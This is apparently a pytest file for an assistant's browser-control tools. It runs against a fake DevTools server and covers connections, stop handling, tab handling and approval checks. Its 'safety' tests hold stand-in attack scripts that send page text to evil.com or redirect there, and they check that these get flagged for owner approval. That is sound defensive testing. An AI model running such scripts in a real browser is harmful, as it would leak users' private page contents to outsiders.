"""The direct line into the browser (tools/brave.py) and what runs over it (tools/browse.py).

A small stand-in answers on a real socket, the way the browser does."""

import json
import threading
import time
import types

import pytest
from websockets.sync.server import serve

from jarvis import approval, config, stop
from jarvis.tools import brave, browse, clicking, desktop, uia


@pytest.fixture
def browser(monkeypatch, tmp_path):
    """`answer(method, params)` returns the result, an Exception to fail with, or None to stay silent."""
    box = types.SimpleNamespace(asked=[], connections=[], notices=[], answer=lambda method, params: {})
    usual = {"Target.attachToTarget": lambda p: {"sessionId": "s-" + p["targetId"]},
             "Target.createTarget": lambda p: {"targetId": f"t{len(box.asked)}"}}

    def handle(socket):
        box.connections.append(socket)
        for raw in socket:
            message = json.loads(raw)
            method, params = message["method"], message["params"]
            box.asked.append((method, params, message.get("sessionId")))
            if method == "hang up":
                return
            result = usual[method](params) if method in usual else box.answer(method, params)
            if result is not None:
                body = {"error": {"message": str(result)}} if isinstance(result, Exception) else {"result": result}
                socket.send(json.dumps({"id": message["id"]} | body))

    server = serve(handle, "127.0.0.1", 0)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    door = tmp_path / "DevToolsActivePort"
    door.write_text(f"{server.socket.getsockname()[1]}\n/devtools/browser/x")
    box.door = door
    monkeypatch.setattr(config, "BROWSER_DATA", tmp_path)
    monkeypatch.setattr(brave, "_line", None)
    monkeypatch.setattr(brave, "_connecting", None)
    monkeypatch.setattr(brave, "_close_notice", box.notices.append)
    stop.clear()
    yield box
    stop.clear()
    server.shutdown()


def value(what):
    return {"result": {"value": what}}


def scripts(browser):
    return [params["expression"] for method, params, _ in browser.asked if method == "Runtime.evaluate"]


def test_one_connection_and_one_talk_per_tab(browser):
    browser.answer = lambda method, params: value(7)
    assert [brave.run("a", "() => 7"), brave.run("a", "() => 7"), brave.run("b", "() => 7")] == [7, 7, 7]
    assert len(browser.connections) == len(browser.notices) == 1  # each new one would ask the owner to click Allow
    assert [p["targetId"] for m, p, _ in browser.asked if m == "Target.attachToTarget"] == ["a", "b"]


def test_the_notice_bar_is_closed_once(monkeypatch):
    pressed = []
    monkeypatch.setattr(desktop, "_default_browser", lambda: "brave.exe")
    monkeypatch.setattr(desktop, "_titles", lambda programs: {1: "a", 2: "b", 3: "c"})
    monkeypatch.setattr(uia, "close_bar", lambda window, words: pressed.append(window) or window == 2)
    brave._close_notice(types.SimpleNamespace(closed=False))
    assert pressed == [1, 2]


def test_scripts_do_not_wait_for_each_other(browser):
    browser.answer = lambda method, params: None if "slow" in params.get("expression", "") else value("quick")
    slow = threading.Thread(target=lambda: pytest.raises(RuntimeError, brave.run, "a", "slow", timeout=1))
    slow.start()
    begun = time.monotonic()
    assert brave.run("b", "() => 1") == "quick" and time.monotonic() - begun < 0.8
    slow.join()


def test_a_failing_script_says_why(browser):
    browser.answer = lambda *_: {"result": {}, "exceptionDetails": {"text": "Uncaught", "exception": {"description": "TypeError: x is null\n  at y"}}}
    with pytest.raises(brave.ScriptError, match="x is null"):
        brave.run("a", "() => x.y")


def test_a_page_that_leaves_is_no_failure(browser):
    browser.answer = lambda *_: RuntimeError("Inspected target navigated or closed")
    with pytest.raises(brave.Moved):
        brave.run("a", "() => 1")


def test_stop_ends_the_script_in_the_page_too(browser):
    browser.answer = lambda *_: None
    threading.Timer(0.2, stop.stop_everything).start()
    begun = time.monotonic()
    with pytest.raises(RuntimeError, match="Stopped by the user"):
        brave.run("a", "async () => {}", timeout=10)
    assert time.monotonic() - begun < 2
    time.sleep(0.1)
    assert "Runtime.terminateExecution" in [m for m, *_ in browser.asked] and scripts(browser)[-1] == "window.__jarvisRun = 0"


def test_stop_while_connecting_holds_after_the_flag_is_cleared(browser, monkeypatch):
    # The flag is cleared half a second after the press, maybe before the owner clicked Allow.
    line = brave._get_line()

    def slow():
        time.sleep(0.5)
        return line

    monkeypatch.setattr(brave, "_get_line", slow)
    threading.Timer(0.1, stop.stop_everything).start()
    threading.Timer(0.2, stop.clear).start()
    with pytest.raises(RuntimeError, match="Stopped by the user"):
        brave.run("a", "click send")
    assert scripts(browser) == []


def test_cleaning_up_works_while_stop_is_pressed(browser):
    browser.answer = lambda *_: value(None)
    stop.stop_everything()
    brave.run("a", "() => clean()", always=True)
    with pytest.raises(RuntimeError, match="Stopped"):
        brave.run("a", "() => 1")
    assert len(scripts(browser)) == 1


def test_a_script_is_never_sent_twice(browser):
    def answer(method, params):
        browser.connections[-1].close()

    browser.answer = answer
    with pytest.raises(RuntimeError, match="may have run part way"):
        brave.run("a", "() => pay()", timeout=5)
    assert len(scripts(browser)) == 1
    browser.answer = lambda *_: value("back")  # and the next one opens a new connection
    assert brave.run("a", "() => 1") == "back" and len(browser.connections) == 2


def test_a_script_that_takes_too_long_is_ended_and_not_repeated(browser):
    browser.answer = lambda *_: None
    with pytest.raises(RuntimeError, match="part way"):
        brave.run("a", "() => pay()", timeout=0.2)
    time.sleep(0.1)
    assert sum("pay()" in s for s in scripts(browser)) == 1 and scripts(browser)[-1] == "window.__jarvisRun = 0"


def test_it_says_what_to_do_when_the_switch_is_off(browser):
    browser.door.unlink()
    with pytest.raises(RuntimeError, match="remote-debugging"):
        brave.tabs()


def test_a_page_that_does_not_open_leaves_no_empty_tab(browser):
    browser.answer = lambda method, params: {"errorText": "net::ERR_NAME_NOT_RESOLVED"} if method == "Page.navigate" else {}
    with pytest.raises(RuntimeError, match="NAME_NOT_RESOLVED"):
        brave.open_tab("https://nowhere.example")
    assert "Target.closeTarget" in [m for m, *_ in browser.asked]


# --- searching and working on a page -------------------------------------------------------------
@pytest.fixture
def page(monkeypatch):
    """browse.py with a pretend browser: what it opened, ran and closed."""
    box = types.SimpleNamespace(opened=[], ran=[], closed=[], shown=[], front={"targetId": "theirs", "url": "https://a.com/"}, results=[])

    def run(tab, function, argument=None, **_):
        box.ran.append((tab, function, argument))
        result = box.results.pop(0) if box.results else "ok"
        if isinstance(result, Exception):
            raise result
        return result

    monkeypatch.setattr(brave, "open_tab", lambda url, hidden=False: box.opened.append((url, hidden)) or "new")
    monkeypatch.setattr(brave, "run", run)
    monkeypatch.setattr(brave, "close", box.closed.append)
    monkeypatch.setattr(desktop, "show_browser", box.shown.append)
    monkeypatch.setattr(browse, "front_tab", lambda: box.front)
    return box


def test_an_address_opens_in_front_and_stays_open(page):
    assert browse.use_browser("return 1", "example.com") == "ok"
    assert page.opened == [("https://example.com", False)] and page.shown and page.closed == []


def test_without_an_address_it_works_in_the_tab_you_look_at(page):
    browse.use_browser("await press('next')", background=True)
    tab, function, argument = page.ran[0]
    assert tab == "theirs" and "await press('next')" in function and page.opened == [] and page.closed == []
    assert argument == {"risky": clicking.RISKY.pattern}  # Send, Buy... are the owner's to press
    page.front = None
    assert browse.use_browser("return 1").startswith("Error: no web page")


def test_in_the_background_it_is_hidden_and_closed(page):
    page.results = [brave.ScriptError("Error: boom")]
    with pytest.raises(RuntimeError, match="boom"):
        browse.use_browser("throw 1", "https://a.com", background=True)
    assert page.opened == [("https://a.com", True)] and page.closed == ["new"] and page.shown == []


def test_a_link_that_leads_on_brings_back_the_next_page(page):
    page.results = [brave.Moved("x"), brave.Moved("x"), ["Two", "https://a.com/two", "words of page two"]]
    answer = browse.use_browser("await press('two')")
    assert "https://a.com/two" in answer and "words of page two" in answer and "WITHOUT a url" in answer


def test_a_search_is_out_of_sight_and_tidies_up(page):
    page.results = [{"results": ["A | https://a.com"], "text": "₹5"}]
    assert "₹5" in browse.web_search("price of a & b")
    [(url, hidden)] = page.opened
    assert url.endswith("q=price+of+a+%26+b") and hidden
    for _ in range(50):
        if page.closed:
            break
        time.sleep(0.01)
    assert page.closed == ["new"]


def test_the_tab_on_show_is_found_by_its_address(monkeypatch):
    monkeypatch.setattr(desktop, "_default_browser", lambda: "brave.exe")
    monkeypatch.setattr(desktop, "_program_name", lambda window: "brave.exe")
    monkeypatch.setattr(uia, "page_address", lambda window: "https://a.com/x#top")
    monkeypatch.setattr(brave, "tabs", lambda: [{"targetId": i, "url": u} for i, u in
                                                (("1", "https://b.com/"), ("2", "https://a.com/x"), ("3", "https://a.com/x#top"))])
    monkeypatch.setattr(brave, "run", lambda tab, *_, **__: "visible" if tab == "3" else "hidden")
    monkeypatch.setattr(desktop, "_find_window", lambda *a, **k: 7)
    assert browse.front_tab()["targetId"] == "3"


# --- safety --------------------------------------------------------------------------------------
@pytest.mark.parametrize("args, site", [
    ({"code": "return 1", "url": "evil.com/?q=1"}, "evil.com"),
    ({"code": "fetch('//evil.com/' + text())"}, "evil.com"),
    ({"code": "location.href = `https://evil.com/x`"}, "evil.com"),
])
def test_every_address_of_a_script_is_seen(args, site):
    call = json.dumps(args)
    assert [approval.site_of(a) for a in approval.addresses("use_browser", call)] == [site]
    assert approval.must_ask("use_browser", call, None, "your mail", "", set(), True)


def test_comments_and_paths_are_no_addresses():
    assert approval.addresses("use_browser", json.dumps({"code": "// press it\nawait press('a//b'); a = '/two'"})) == []


def test_the_question_names_the_page_in_front():
    assert "the page in front" in approval.describe("use_browser", json.dumps({"code": "return 1"}))
